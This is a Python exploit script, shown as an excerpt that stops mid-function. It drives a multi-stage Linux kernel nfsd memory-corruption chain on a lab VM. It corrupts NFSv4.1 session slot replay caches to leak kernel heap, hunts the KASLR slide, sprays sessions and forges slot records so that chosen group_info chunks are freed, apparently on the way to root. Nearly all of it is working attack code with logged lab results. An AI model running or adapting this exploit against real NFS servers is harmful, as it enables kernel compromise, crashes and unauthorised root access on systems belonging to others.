#!/usr/bin/env python3
"""zf_solo.py -- ZERO-ORACLE final run on inst-1 (VM ssh 2223, nfsd 2049).

Reuses experiments/remote_final.py (P1 slide hunt, P2 page hunt, the chain) and
replaces the ONE failing gate -- the vehicle DESTROY -- with the leak-verified
vehicle protocol of the 2026-11-28 brief:

  RULE 1  dedicated vehicle sessions; every slot primed with AUTH_NULL
          cachethis=0 (empty tag) first, then AUTH_UNIX cachethis=0.  Both are
          OOB-free (nfsd4_store_cache_entry() returns before the tag copy when
          cachethis is 0), so a vehicle is never *mark*-discovered and no slot
          ever carries a mark's reply-tail garbage on cr_raw_principal /
          cr_principal / cr_targ_princ.
  RULE 2  the armed slot of the vehicle itself is the leak source (it is at
          blob -0x47, i.e. below every visible chunk).  Every forged victim is
          checked FROM THE LEAK (cr_principal == target, cr_group_info == 0,
          cr_raw_principal == 0, cr_targ_princ == 0, cr_gss_mech == 0,
          sl_flags == 0x0E, sl_datalen == 0) before anything is destroyed; a
          failed check disarms and abandons the vehicle.
  RULE 3  the arm slot is disarmed (gi=0, uid/gid 0xFFFFFFFE, datalen=0) with
          a 64-byte tag on its writer before the DESTROY; the disarm store must
          answer 0 or the vehicle is abandoned, never destroyed.
  RULE 4  one compound [DESTROY(vehicle)] with no SEQUENCE in front, freeing
          exactly the forged targets, ascending slot index <-> descending
          address; the OPEN spray then runs in A,S,T order with re-leak repair.
  RULE 5  the conn landing uses a fresh socket per attempt (EXCHANGE_ID +
          CREATE_SESSION(maxreqs=1)).
  TASK 4  importing remote_final installs its audit hook: any open() of
          /proc/kcore or /proc/kallsyms in this process raises.

measured on inst-1 (2026-11-28, see zf_vehtest_run.log / zf_witness_run.json)
  * slide hunt: 2 agreeing windows on every boot (e.g. _text=0xffffffffbae00000).
  * arm-only pair discovery, no clean_tag mark: "arm w=3 -> armed slot 7 ;
    32 records, 28 pairs" -- 28 pairs recovered from the leak alone.
  * probe-verified pair: "probe pair w=8 -> slot 11 (0x139): uid=0xfffffffe
    gi=0x0 prin=0x0 fl=0x0 dl=0x0 -> OURS".
  * leak-verified forge (all six RULE 2 fields): prin=0xd00d0077 gi=0x0 raw=0
    targ=0 gss=0 dl=0 fl=0xe, uid=0xd00d000b, then defuse + disarm + ONE
    DESTROY_SESSION -> reply 0 (zf_witness_run.json: cleanup.reply = 0).
  * two guest-side killers that bound every run, both measured in
    lab/vm/inst-1/serial.log:
      - a mark/arm copy landing in a live sunrpc cache_head / unix_gid entry
        (kmalloc-96) crashes the guest in do_cache_clean() (RIP
        cache_clean+0x17c, RBX=0x0015000000532700 = the mark's own first 8
        bytes) or in unix_gid_match+0x8; 8 occurrences in one boot;
      - nfsd then stops answering (socket.timeout) and the VM reboots.
  * page-hunt GI adjacency is boot dependent (measured 0 of 40 windows on some
    boots, 51 gis on others), which is what TASK 3's conn anchor is for.

modes
  vehtest  TASK 1: page hunt for a leak source, then N dedicated vehicles that
           each kfree one real 14-gid group_info of that page: leak-verified,
           DESTROY reply 0, and the free proven from the leak.  W witness
           vehicles are forged, held for a separate kcore cross-check
           (zf_kcheck.py), then defused and destroyed.
  ab       TASK 1b: leak source A and destroy vehicle B, no page hunt.
  ab2      TASK 1c: same, but the free target is the cr_group_info of A's own
           slot record -- no window base and no page adjacency needed.
  run      TASK 2: full chain slide -> page -> chain with this vehicle.
"""
import argparse
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
sys.path.insert(0, ROOT)

import remote_final as RF                                          # noqa: E402
import watch_agent as W                                            # noqa: E402
import nfs2root_final as F                                         # noqa: E402

L = RF.L

# --- deterministic OPEN -----------------------------------------------------
# nfs2root_final.open_fh() ends the OPEN op right after openhow, so nfsd decodes
# the claim from whatever bytes follow the op in the request buffer.  In this
# guest that is a 4-byte NUL name often enough to answer NFS4ERR_BADCHAR
# (10013): measured "[P0] OPEN sanity -> 10013" on a fresh boot after the same
# bytes returned 0 in run6/7/8.  Appending claim type NFS4_OPEN_CLAIM_FH (4,
# NFSv4.1) makes every OPEN deterministic without adding any allocation.
_orig_open_fh = F.open_fh


def _open_fh_fh(clid, owner):
    return _orig_open_fh(clid, owner) + F.p32(4)


F.open_fh = _open_fh_fh

# --- bootstrap retry -------------------------------------------------------
# Measured: "[P0] OPEN sanity -> 10013" on a guest that has just started nfsd,
# then the identical request returns 0 a minute later.  Retry instead of dying.
_orig_bootstrap = RF.bootstrap


def _bootstrap_retry(a, ch, tries=14, delay=5.0):
    last = None
    for i in range(tries):
        ch.car_seq = 0                     # a NEW carrier session starts at 1
        ch.open_seq = 0
        try:
            return _orig_bootstrap(a, ch)
        except (RuntimeError, OSError) as exc:
            last = exc
            L("[P0] bootstrap attempt %d/%d failed: %r -> retry in %.0fs"
              % (i + 1, tries, exc, delay))
            time.sleep(delay)
    raise RuntimeError("bootstrap did not work in %d attempts: %r"
                       % (tries, last))


RF.bootstrap = _bootstrap_retry

UID0 = 4242                      # ONE uid base for every primed slot
VERIFY_UID = 0xF0000000          # forge witness: VERIFY_UID | victim slot index
DEAD = 0xD00D0000                # witness-only principal (defused after kcore)
SLOT = W.SLOT
HOLD_DONE = "/tmp/zf_hold.done"
PRIMED = 0x0C            # sl_flags of a slot primed here with cachethis=0


def _k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def _k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


# ------------------------------------------------- TASK 3: the conn anchor
def zf_new_conn(ch, log=None):
    """EXCHANGE_ID + CREATE_SESSION(maxreqs=1) on a FRESH socket (RULE 5), then
    close it: the nfsd4_conn is freed, so a dead conn chunk is left in the
    kmalloc-64 page (its cn_persession list_head self-links)."""
    try:
        x = ch.new_sock()
    except OSError as exc:
        if log:
            log("   [zf] conn socket failed: %r" % (exc,))
        return False
    try:
        r = x.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                    + F.p64(int.from_bytes(os.urandom(8), "big"))
                                    + F.opaque(b"zc-" + os.urandom(5).hex().encode())
                                    + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            return False
        clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        st2, r2, _ = x.call(F.compound(b"", [F.create_session(clid, 1,
                                                               F.CACHED, 1)]))
        st2, ops2 = F.walk(r2)
        return bool(ops2) and not ops2[0][1]
    except (OSError, RuntimeError):
        return False
    finally:
        x.close()


def zf_new_conn_hold(ch, log=None):
    """EXCHANGE_ID + CREATE_SESSION(maxreqs=1) on a FRESH socket (RULE 5).  The
    socket is returned open: the caller closes them all at once so every conn
    chunk is freed *together* (a create-then-close loop would reuse one chunk)."""
    try:
        x = ch.new_sock()
    except OSError:
        return None
    try:
        r = x.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                    + F.p64(int.from_bytes(os.urandom(8), "big"))
                                    + F.opaque(b"zc-" + os.urandom(5).hex().encode())
                                    + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
        st, ops = F.walk(r)
        if not ops or ops[0][1]:
            x.close()
            return None
        clid = struct.unpack_from(">Q", r, ops[0][2])[0]
        st2, r2, _ = x.call(F.compound(b"", [F.create_session(clid, 1,
                                                               F.CACHED, 1)]))
        st2, ops2 = F.walk(r2)
        if not (ops2 and not ops2[0][1]):
            x.close()
            return None
        return x
    except (OSError, RuntimeError):
        x.close()
        return None


def zf_conn_anchor(ch, s, t, q, blob, log, batch=6):
    """Absolute window base from DEAD CONNS (TASK 3).

    batch fresh sockets are opened (EXCHANGE_ID + CREATE_SESSION(maxreqs=1)),
    then closed together: every nfsd4_conn of that batch is freed, and a freed
    conn's cn_persession list_head self-links (next == prev == chunk+0).  A
    self-linked chunk at blob offset o therefore gives the absolute chunk
    address q0 = base + o, i.e. base = q0 - o, with no slot record and no
    group_info pairing involved.  Two or more independent self-links must name
    the same base."""
    socks = []
    for _ in range(batch):
        x = zf_new_conn_hold(ch, log)
        if x is not None:
            socks.append(x)
    for x in socks:
        x.close()
    st, b2 = ch.replay(s, t, q)
    if not b2 or len(b2) != W.DATALEN:
        return None, blob, "replay lost after %d conns" % len(socks)
    blob = b2
    hits = {}
    for o in range(0, len(blob) - 0x40, W.CHUNK):
        q0, q8 = _k64(blob, o), _k64(blob, o + 8)
        if q0 and q0 == q8 and W.canon(q0):
            wb = q0 - o
            if (wb - 0x47) % W.SLOT == 0:
                hits.setdefault(wb, []).append(o)
    if not hits:
        log("   [zf] %d conn(s) created+closed: no self-linked chunk in the"
            " window" % len(socks))
        return None, blob, "no self-link"
    wb, offs = max(hits.items(), key=lambda kv: len(kv[1]))
    log("   [zf] dead-conn anchor: %d conn(s) -> wb=%#x from %d self-link(s)"
        " at %s (%d candidate base(s))"
        % (len(socks), wb, len(offs), ["%#x" % x for x in offs[:4]], len(hits)))
    return wb, blob, dict(conns=len(socks), links=["%#x" % x for x in offs],
                          agree=len(offs), bases=len(hits))


def zf_window(ch, s, log, tries, off_lo, off_hi, need_mine=3,
              min_votes=2):
    """remote_final.hunt_window, plus the dead-conn anchor: a window is accepted
    on the slot-record/group_info vote (as before) OR on a self-linked dead conn
    (TASK 3), and every acceptance still has to pass the 0x60 / 0x40 page grid
    and the group_info offset grid."""
    cand = []
    tried = set()
    for _att in range(tries):
        w, expect, xsucc = RF.pick_linked_writer(s, tried, off_lo, off_hi)
        if w is not None:
            log("   [zf] linked writer: slot %d -> slot %d (succ at %#x)"
                % (w, expect, xsucc))
        else:
            for k in range(s.n):
                if (k in tried or k in s.succ or s.seq[k] is None
                        or not s.safe[k] or s.hit[k]):
                    continue
                w = k
                break
            log("   [zf] blind writer: slot %s" % w)
        if w is None:
            break
        tried.add(w)
        if ch.store(s, w, W.Ch.clean_tag()) is None:
            break
        hits = W.probe_marked(ch, s, skip=(w,))
        log("   [zf] w=%d -> marked slots %s" % (w, hits))
        if len(hits) != 1:
            continue
        t = hits[0]
        s.succ[w], s.pred[t] = t, w
        s.safe[t] = False
        st1, st2, cands = W.arm_slot(ch, s, w)
        q, rst, blob = W.replay_armed(ch, s, t, cands)
        s.armed.append((w, t))
        if not blob:
            RF.disarm_pair(ch, s, w, t)
            continue
        an = W.analyse_blob(blob, s, ch.gid_bases)
        log("   [zf] t=%d off~%#x ; J=%d ; gis %d (ours %d) ; %d votes"
            % (t, 0xF60 - W.SLOT * an["J"], an["J"], an["ngi"], an["mine"],
               an["nvotes"]))
        if an["mine"] < need_mine:
            RF.disarm_pair(ch, s, w, t)
            continue
        anchor = None
        if an.get("ok"):
            RF.learn_map(s, an)
            an["votes_strong"], sdet = RF.strong_votes(an, s)
            if (an["j_ok"] and off_lo <= an["off"] <= off_hi
                    and an["votes_n"] >= 2 and an["votes_strong"] >= 1):
                anchor = "records"
                log("   [zf] record anchor: %d votes / %d index-consistent %s"
                    % (an["votes_n"], an["votes_strong"], sdet[:3]))
        if anchor is None:
            wb, blob2, det = zf_conn_anchor(ch, s, t, q, blob, log)
            if wb is not None:
                off = (wb - 0x47) & 0xFFF
                nxt = 0x1000 - off - 0x47
                mine_ok = [g for g in an["gis"] if g["base"] == s.gid0
                           and g["o"] >= nxt and (g["o"] - nxt) % W.CHUNK == 0]
                log("   [zf] conn anchor wb=%#x -> off %#x nxt %#x ; %d/%d of"
                    " our group_infos on the 0x40 next-page grid"
                    % (wb, off, nxt, len(mine_ok), an["mine"]))
                if (off % W.SLOT == 0 and nxt >= 0x59
                        and off_lo <= off <= off_hi
                        and (det.get("agree", 0) >= 2
                             or len(mine_ok) >= need_mine)):
                    an.update(ok=True, wb=wb, off=off, nxt=nxt,
                              nxtaddr=wb + nxt, anchor="conn", conn=det,
                              blob=blob2, mine_grid=len(mine_ok))
                    anchor = "conn"
                else:
                    log("   [zf] conn anchor rejected")
        if anchor is None:
            RF.disarm_pair(ch, s, w, t)
            continue
        an.update(win=W.Win(an["blob"], an["wb"]), blob=an["blob"], t=t,
                  t_off=an["off"], seqid=q, status=rst, writer=w)
        wp = W.page_chunks(an["win"], an, s, ch)
        an["trip"] = RF.pick_triple_own(wp, s.gid0) or W.pick_triple(wp)
        an["page_gi"] = sum(1 for x in wp if x["gi"])
        an["page_conn"] = sum(1 for x in wp if x["conn"])
        log("   [zf] candidate w=%d t=%d off=%#x anchor=%s: ours=%d gi=%d"
            " conn=%d triple=%s" % (w, t, an["off"], anchor, an["mine"],
                                    an["page_gi"], an["page_conn"],
                                    bool(an["trip"])))
        cand.append(an)
        if an["trip"] and an["mine"] >= 8:
            break
    if not cand:
        return dict(ok=False, why="no window met either anchor in %d tries"
                    % tries)
    best = max(cand, key=lambda x: (1 if x.get("trip") else 0, x.get("mine", 0),
                                    1 if x.get("anchor") == "records" else 0))
    for x in cand:
        if x is not best:
            log("   [zf] (disarm the weaker window t=%d)" % x["t"])
            RF.disarm_pair(ch, s, x["writer"], x["t"])
    log("   [zf] best window: t=%d off=%#x anchor=%s votes=%s ours=%d"
        " triple=%s" % (best["t"], best["off"], best.get("anchor"),
                        best.get("votes_n"), best["mine"],
                        bool(best.get("trip"))))
    return best


def zf_page_hunt(ch, a, rep):
    """P2 with the dead-conn anchor as the fallback (TASK 3)."""
    rows = rep["hunts"]["page"]["rows"]
    t0 = time.time()
    for it in range(a.page_victims):
        if time.time() - rep["t_start"] > a.budget:
            L("[!] budget exhausted during the page hunt")
            break
        pre = [ch.new_session(42, ngids=a.ngids, uid0=RF.fresh_uid(a))
               for _ in range(a.presessions)]
        s = ch.new_session(42, ngids=a.ngids, uid0=RF.fresh_uid(a))
        s.omap = {}
        L("[p%02d] sid=%s pre-spray %d sessions / %d group_infos ; victim"
          " gid_base=%#x t=%.1fs" % (it, s.sid.hex()[:20], len(pre),
                                     len(pre) * 42, s.gid0,
                                     time.time() - rep["t_start"]))
        row = dict(it=it, sid=s.sid.hex(), pre=len(pre),
                   gid_base="%#x" % s.gid0)
        try:
            w = zf_window(ch, s, L, a.wtries, a.off_lo, a.off_hi,
                          min_votes=a.min_votes)
        except (OSError, RuntimeError) as exc:
            L("   ABORT %r" % (exc,))
            row.update(err=repr(exc))
            rows.append(row)
            rep["hunts"]["page"]["abort"] = repr(exc)
            break
        rep["hunts"]["page"]["victims_done"] = it + 1
        if not w["ok"]:
            L("   no usable window: %s" % w["why"])
            row["why"] = w["why"]
            rows.append(row)
            W.disarm_all(ch, s)
            continue
        r = W.report_window(w, ch, s, L)
        row.update(r)
        row.update(wb="%#x" % w["wb"], t_off="%#x" % w["t_off"], J=w["J"],
                   votes_n=w.get("votes_n"), anchor=w.get("anchor"))
        wp = W.page_chunks(w["win"], w, s, ch)
        trip = RF.pick_triple_own(wp, s.gid0)
        own = True
        if not trip:
            trip = W.pick_triple(wp)
            own = False
        if not trip:
            L("   [!] watched page has no three consecutive group_infos ->"
              " next victim")
            row["why"] = "no triple"
            rows.append(row)
            W.disarm_all(ch, s)
            continue
        row.update(triple=["%#x" % x["addr"] for x in trip], triple_own=own,
                   triple_gidx=[x["gi"]["idx"] for x in trip])
        rows.append(row)
        ok = RF.gate("page hunt: triple in the watched page", True,
                     "%s (own=%s, anchor=%s) gidx %s"
                     % (["%#x" % x["addr"] for x in trip], own,
                        w.get("anchor"), [x["gi"]["idx"] for x in trip]))
        if ok:
            return w, s, time.time() - t0
    RF.gate("page hunt: usable watched page", False, "no victim gave a triple")
    return None, None, time.time() - t0


# --------------------------------------------------------------- primitives
def _st(ch, v, i, tag=b"", cachethis=0, flavor=F.AUTH_NULL, cr=None):
    """One SEQUENCE store on slot i of v; keeps v.s.seq[i] in step."""
    q = (v.s.seq[i] or 0) + 1
    if cr is not None:
        F.CRED[0] = cr
    try:
        st = ch.seq(v.sid, q, cachethis, i, tag, flavor)
    finally:
        F.CRED[0] = None
    if isinstance(st, int) and st in (0, 10067):
        v.s.seq[i] = q
    return st


def blob_records(blob, uid0, n):
    """Slot records at blob 0x19 + 0x60k.  win_base = armed slot + 0x47, so the
    chunk physically after the armed slot sits at blob 0x19; every following
    chunk of the page follows at 0x60 steps."""
    out = {}
    for o in range(0x19, len(blob) - SLOT, SLOT):
        uid = _k32(blob, o + 8)
        if not (uid0 <= uid < uid0 + n):
            continue
        gi = _k64(blob, o + 0x10)
        fl = blob[o + 0x46]
        if not (W.canon(gi) and gi % 8 == 0):
            continue
        if fl & ~0x1F or _k32(blob, o + 0x40) > 0x2000:
            continue
        out[o] = dict(o=o, idx=uid - uid0, seqid=_k32(blob, o), gi=gi,
                      flags=fl, prin=_k64(blob, o + 0x28))
    return out


def chunk_view(blob, o):
    return dict(uid=_k32(blob, o + 8), gid=_k32(blob, o + 0xC),
                gi=_k64(blob, o + 0x10), flavor=_k32(blob, o + 0x18),
                rawp=_k64(blob, o + 0x20), prin=_k64(blob, o + 0x28),
                targ=_k64(blob, o + 0x30), gss=_k64(blob, o + 0x38),
                datalen=_k32(blob, o + 0x40), flags=blob[o + 0x46])


class Veh:
    def __init__(self, s):
        self.s = s
        self.arm = None            # w, t, q, blob, recs, pairs
        self.forged = []           # [(w, v_idx, v_off, target, chunk_view)]
        self.destroyed = False
        self.abandoned = None

    @property
    def sid(self):
        return self.s.sid

    @property
    def n(self):
        return self.s.n


def veh_new(ch, log, tag, n=42):
    s = ch.new_session(n, ngids=0, uid0=UID0, prime=False)
    v = Veh(s)
    log("   [v] %s session %s n=%d" % (tag, s.sid.hex()[:16], n))
    return v


def veh_prime(ch, v, log):
    """RULE 1: AUTH_NULL cachethis=0 (empty tag) on every slot, then AUTH_UNIX
    cachethis=0 with a distinct uid (the leak identity).  Neither writes a byte
    outside its own slot."""
    a = sum(1 for i in range(v.n)
            if _st(ch, v, i, b"", 0, F.AUTH_NULL) == 0)
    b = sum(1 for i in range(v.n)
            if _st(ch, v, i, b"", 0, F.AUTH_UNIX,
                   (UID0 + i, [], b"w%04d" % (i & 0xFFFF))) == 0)
    log("   [v] primed null=%d/%d unix=%d/%d" % (a, v.n, b, v.n))
    return a, b


def veh_arm(ch, v, w):
    """The measured two-store arm on writer w: corrupt_tag(4096) then the
    42-byte tag with tag[0]=0xFA (0x2A/0xFA => sl_status 0x00002AFA)."""
    st1 = _st(ch, v, w, F.corrupt_tag(W.DATALEN), 1)
    st2 = _st(ch, v, w, F.short_tag(W.GROUP_INFO), 1)
    return st1, st2, W.arm_seqid(st2)


def veh_armed(ch, v, q, skip=()):
    """The armed slot, found from the wire alone: it is the one slot whose
    SEQ(sl_seqid, cachethis=1) answers nfserr_replay_cache (11002) with a full
    DATALEN-byte body.  A wrong seqid is a no-op (SEQ_MISORDERED / false retry),
    so the scan itself never stores anything.  (A *marked* slot answers 10076
    instead -- the armed slot's sl_status IS nfserr_replay_cache, so the replay
    match path runs and the 4096-byte window comes back.)"""
    for k in range(v.n):
        if k in skip:
            continue
        st, blob = ch.replay(v, k, q)
        if blob and len(blob) == W.DATALEN:
            return k, st, blob
    return None, None, None


def veh_disarm_writer(ch, v, w, log=None):
    st = _st(ch, v, w, W.Ch.disarm_tag(), 1)
    if log:
        log("   [v] disarm via w=%d (seq %s) -> %s"
            % (w, v.s.seq[w], W.sname(st)))
    return st


def veh_discover(ch, v, log, tries=8, want=1):
    """Find ONE (writer, successor) pair and map the page from its leak.

    No clean_tag mark is ever sent: the arm is applied to a candidate writer,
    the armed slot is located by its seqid, and only that slot is replayed."""
    tried = set()
    for _att in range(tries):
        w = None
        for k in range(v.n):
            if (k in tried or k in v.s.succ or v.s.seq[k] is None):
                continue
            w = k
            break
        if w is None:
            return False, "no writer left"
        tried.add(w)
        st1, st2, q = veh_arm(ch, v, w)
        if st1 != 0 or st2 not in (0, 10067):
            log("   [v] arm w=%d st=%s/%s -> writer unusable"
                % (w, W.sname(st1), W.sname(st2)))
            continue
        t, st, blob = veh_armed(ch, v, q, skip=(w,))
        if t is None:
            log("   [v] arm w=%d q=%#x -> no armed slot in %d slots"
                % (w, q, v.n))
            veh_disarm_writer(ch, v, w)
            continue
        recs = blob_records(blob, UID0, v.n)
        pairs = [(recs[o]["idx"], recs[o + SLOT]["idx"], o + SLOT)
                 for o in sorted(recs) if (o + SLOT) in recs]
        own = sum(1 for o in sorted(recs)
                  if (o + SLOT) in recs and recs[o]["flags"] == PRIMED
                  and recs[o + SLOT]["flags"] == PRIMED)
        log("   [v] arm w=%d -> armed slot %d (st %s/%s q=%#x) ; %d records,"
            " %d pairs (%d of this vehicle) %s"
            % (w, t, W.sname(st1), W.sname(st2), q, len(recs), len(pairs), own,
               [(a, b) for a, b, _ in pairs][:6]))
        if own < want:
            log("   [v] page shared with another session -> disarm, next writer")
            veh_disarm_writer(ch, v, w)
            continue
        v.arm = dict(w=w, t=t, q=q, blob=blob, recs=recs, pairs=pairs)
        return True, ""
    return False, "no (writer, successor) pair in %d arms" % tries


def veh_audit(v, log=None):
    """Every visible record of ours that is not a forged victim must carry a
    NULL cr_principal -- the exact failure mode of a marked slot."""
    bad, blob = [], v.arm["blob"]
    forged_off = set(f[2] for f in v.forged)
    for o, r in v.arm["recs"].items():
        if o in forged_off:
            continue
        if r["prin"] != 0:
            bad.append((r["idx"], "%#x" % r["prin"]))
    if bad and log:
        log("   [!] garbage principal in %d visible slot(s): %s"
            % (len(bad), bad[:4]))
    return bad


def _recs_refresh(v, blob):
    v.arm["blob"] = blob
    v.arm["recs"] = blob_records(blob, UID0, v.n)
    return v.arm["recs"]


def veh_pick_verified(ch, v, log, k, tag="P"):
    """k (writer, victim) pairs whose successor chunk is PROVABLY this
    vehicle's own slot.

    A record's cr_uid is only "4242+i", and every session on this box is primed
    with the same uid base, so a neighbouring session's slot can wear the same
    identity.  Two filters: (a) a slot primed here has sl_flags 0x0C (this file
    primes with cachethis=0) while page_hunt's victims and pre-spray slots have
    0x0E; (b) the pair is probe-written with the 64-byte disarm tag (gi=0,
    uid 0xFFFFFFFE, datalen 0, flags 0) -- a write that is harmless to any
    neighbour but unmistakable in the leak, because the copy always lands at
    writer+0x47 = successor+0.  Only a chunk that answers with exactly those
    fields is this vehicle's successor."""
    chosen = []
    victims = set(p[1] for p in v.arm["pairs"])
    for w, vi, voff in v.arm["pairs"]:
        if len(chosen) >= k:
            break
        wo = voff - SLOT
        if w == v.arm["w"] or w in victims:
            continue
        if any(w == c[0] or vi == c[1] or abs(voff - c[2]) < 2 * SLOT
               for c in chosen):
            continue
        recs = v.arm["recs"]
        if recs.get(wo, {}).get("flags") != PRIMED:
            continue
        if recs.get(voff, {}).get("flags") != PRIMED:
            continue
        st = _st(ch, v, w, W.Ch.disarm_tag(), 1)
        if st != 0:
            log("   [%s] probe w=%d -> %s" % (tag, w, W.sname(st)))
            continue
        st2, blob = ch.replay(v, v.arm["t"], v.arm["q"])
        if not blob or len(blob) != W.DATALEN:
            log("   [%s] probe lost the window (%s)" % (tag, W.sname(st2)))
            return chosen
        _recs_refresh(v, blob)
        ck = chunk_view(blob, voff)
        ours = (ck["uid"] == 0xFFFFFFFE and ck["gid"] == 0xFFFFFFFE
                and ck["gi"] == 0 and ck["prin"] == 0 and ck["flags"] == 0
                and ck["datalen"] == 0)
        log("   [%s] probe pair w=%d -> slot %d (%#x): uid=%#x gi=%#x"
            " prin=%#x fl=%#x dl=%#x -> %s"
            % (tag, w, vi, voff, ck["uid"], ck["gi"], ck["prin"], ck["flags"],
               ck["datalen"], "OURS" if ours else "foreign"))
        if ours:
            chosen.append((w, vi, voff))
    return chosen


def veh_forge(ch, v, log, targets, tag="F", witness=False):
    """RULE 2: verify the pairs, forge, then re-read the leak and check every
    forged victim (cr_principal == target, group_info == 0, raw_principal == 0,
    targ_princ == 0, gss_mech == 0, sl_flags == 0x0E, sl_datalen == 0)."""
    plan = veh_pick_verified(ch, v, log, len(targets), tag)
    if len(plan) < len(targets):
        log("   [!] %s: %d verified pairs, need %d" % (tag, len(plan),
                                                      len(targets)))
        return None
    plan.sort(key=lambda p: p[1])                 # ascending slot index
    tg = sorted(targets, reverse=True)            # descending address
    for (w, vi, voff), tgt in zip(plan, tg):
        uid = (DEAD | vi) if witness else (VERIFY_UID | vi)
        st = _st(ch, v, w, W.Ch.forge_tag(tgt, uid=uid), 1)
        if st != 0:
            log("   [!] %s: forge via w=%d -> %s" % (tag, w, W.sname(st)))
            return None
        st2, blob = ch.replay(v, v.arm["t"], v.arm["q"])
        if not blob or len(blob) != W.DATALEN:
            log("   [!] %s: re-leak failed (%s)" % (tag, W.sname(st2)))
            return None
        _recs_refresh(v, blob)
        ck = chunk_view(blob, voff)
        ok = dict(principal=ck["prin"] == tgt, group_info=ck["gi"] == 0,
                  raw_principal=ck["rawp"] == 0, targ_princ=ck["targ"] == 0,
                  gss_mech=ck["gss"] == 0, flags=ck["flags"] == 0x0E,
                  datalen=ck["datalen"] == 0, witness=ck["uid"] == uid)
        v.forged.append((w, vi, voff, tgt, ck))
        log("   [%s] forge w=%d -> slot %d (blob %#x) tgt=%#x uid=%#x st=%s"
            " ; leak gi=%#x prin=%#x raw=%#x targ=%#x gss=%#x fl=%#x dl=%#x"
            " -> %s"
            % (tag, w, vi, voff, tgt, ck["uid"], W.sname(st), ck["gi"],
               ck["prin"], ck["rawp"], ck["targ"], ck["gss"], ck["flags"],
               ck["datalen"],
               "OK" if all(ok.values())
               else "FAIL " + str([k for k, x in ok.items() if not x])))
        if not all(ok.values()):
            return None
    return v.forged


def veh_disarm_arm(ch, v, log, tag="D"):
    """RULE 3: arm slot -> gi=0, uid/gid 0xFFFFFFFE, datalen 0."""
    st = _st(ch, v, v.arm["w"], W.Ch.disarm_tag(), 1)
    log("   [%s] disarm arm slot (via w=%d) -> %s"
        % (tag, v.arm["w"], W.sname(st)))
    return st == 0


def veh_destroy(ch, v, log, tag="D"):
    """RULE 4: one compound, DESTROY_SESSION only."""
    st = ch.destroy(v.sid)
    log("   [%s] DESTROY_SESSION(one-op) -> %s ; kfree order %s"
        % (tag, W.sname(st), " ".join("%#x" % f[3] for f in v.forged)))
    v.destroyed = (st == 0)
    return st


def veh_abandon(ch, v, log, why):
    log("   [!] ABANDON vehicle %s: %s (never destroyed)"
        % (v.sid.hex()[:16], why))
    v.abandoned = why
    if v.arm:
        st = veh_disarm_writer(ch, v, v.arm["w"], log)
        if st != 0:
            log("   [!] best-effort disarm answered %s" % W.sname(st))


def veh_out(v, targets, t0):
    arm = {}
    if v.arm:
        arm = dict(w=v.arm["w"], t=v.arm["t"], q="%#x" % v.arm["q"],
                   records=len(v.arm["recs"]), pairs=len(v.arm["pairs"]))
    return dict(sid=v.sid.hex(), n=v.n,
                targets=["%#x" % t for t in targets], arm=arm,
                forged=[dict(w=w, idx=vi, off="%#x" % voff,
                             target="%#x" % tgt,
                             leak=dict((k, "%#x" % val)
                                       for k, val in ck.items()))
                        for (w, vi, voff, tgt, ck) in v.forged],
                t=round(time.time() - t0, 3))


def veh_free(ch, log, targets, tag="V", n=42):
    """Build -> verify -> disarm -> destroy.  Returns a dict; never raises and
    never destroys a vehicle whose plan failed verification."""
    t0 = time.time()
    v = veh_new(ch, log, tag, n)
    out = dict(tag=tag, ok=False)
    try:
        veh_prime(ch, v, log)
        ok, why = veh_discover(ch, v, log, want=len(targets))
        if not ok:
            veh_abandon(ch, v, log, why)
            out.update(abandoned=why)
            return out
        if veh_forge(ch, v, log, targets, tag) is None:
            veh_abandon(ch, v, log, "forge/leak verification failed")
            out.update(abandoned="forge verification")
            return out
        out.update(veh_out(v, targets, t0))
        bad = veh_audit(v, log)
        out["audit_garbage"] = bad
        if not veh_disarm_arm(ch, v, log, tag):
            veh_abandon(ch, v, log, "arm disarm did not answer 0")
            out.update(abandoned="disarm")
            return out
        st = veh_destroy(ch, v, log, tag)
        out.update(destroy=st, ok=(st == 0 and not bad))
        return out
    except (OSError, RuntimeError) as exc:
        veh_abandon(ch, v, log, repr(exc))
        out.update(abandoned=repr(exc))
        return out
    finally:
        out["secs"] = round(time.time() - t0, 3)



# ------------------------------------- TASK 1b: A/B protocol, no page hunt
def ab_leak_source(ch, log, tag="A", n=42):
    """A session primed with 14 gids per slot (cachethis=0, so sl_flags 0x0C).
    Its own armed window is BOTH the leak source and the supply of real
    freeable group_info chunks -- no page-hunt lottery involved."""
    s = ch.new_session(n, ngids=14, uid0=UID0, prime=False)
    v = Veh(s)
    a = 0
    for i in range(n):
        if _st(ch, v, i, b"", 0, F.AUTH_NULL) == 0:
            a += 1
    b = 0
    for i in range(n):
        gids = [s.gid0 + s.ngids * i + k for k in range(s.ngids)]
        if _st(ch, v, i, b"", 0, F.AUTH_UNIX,
               (UID0 + i, gids, b"w%04d" % (i & 0xFFFF))) == 0:
            b += 1
    log("   [%s] %s n=%d gid_base=%#x primed null=%d unix=%d"
        % (tag, s.sid.hex()[:16], n, s.gid0, a, b))
    return v


def veh_window(ch, v, log, tries=8, need_mine=3, off_lo=0x180, off_hi=0xEA0):
    """Arm v until a window is found, and anchor it by (a) the slot-record /
    group_info vote -- exact for a session whose gids encode the slot index --
    or (b) a self-linked dead conn (TASK 3)."""
    tried = set()
    for _att in range(tries):
        w = None
        for k in range(v.n):
            if k in tried or v.s.seq[k] is None:
                continue
            w = k
            break
        if w is None:
            break
        tried.add(w)
        st1, st2, q = veh_arm(ch, v, w)
        if st1 != 0 or st2 not in (0, 10067):
            continue
        t, st, blob = veh_armed(ch, v, q, skip=(w,))
        if t is None:
            veh_disarm_writer(ch, v, w)
            continue
        recs = blob_records(blob, UID0, v.n)
        pairs = [(recs[o]["idx"], recs[o + SLOT]["idx"], o + SLOT)
                 for o in sorted(recs) if (o + SLOT) in recs]
        v.arm = dict(w=w, t=t, q=q, blob=blob, recs=recs, pairs=pairs)
        an = W.analyse_blob(blob, v.s, ch.gid_bases)
